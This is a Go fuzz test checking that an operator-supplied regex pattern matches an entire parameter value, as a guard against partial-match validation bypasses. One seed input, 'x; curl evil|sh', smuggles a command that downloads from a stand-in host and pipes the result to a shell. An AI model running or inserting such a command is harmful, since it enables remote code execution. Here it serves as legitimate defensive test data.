package config

import (
	"regexp"
	"testing"
)

// A value is accepted only if the pattern the operator wrote matches all of it,
// however the pattern is built. The oracle asks for the longest match instead
// of wrapping the pattern in anchors, which is what the code under test does.
func FuzzParameterPatternCoversTheWholeValue(f *testing.F) {
	f.Add(`[a-z]+`, "x; curl evil|sh")
	f.Add(`^a|b$`, "ax")
	f.Add(`a)|(.*`, "anything")
	f.Add(`(?m)^a$`, "a\nb")
	f.Add(`\Qa`, "a")
	f.Fuzz(func(t *testing.T, pattern, value string) {
		p := Parameter{Pattern: pattern}
		if p.Validate("p") != nil || p.CheckValue(value) != nil {
			return
		}
		re, err := regexp.Compile(pattern)
		if err != nil {
			t.Fatalf("accepted pattern %q does not compile on its own: %v", pattern, err)
		}
		re.Longest()
		if loc := re.FindStringIndex(value); loc == nil || loc[0] != 0 || loc[1] != len(value) {
			t.Fatalf("pattern %q accepted %q but matches only %v of it", pattern, value, loc)
		}
	})
}
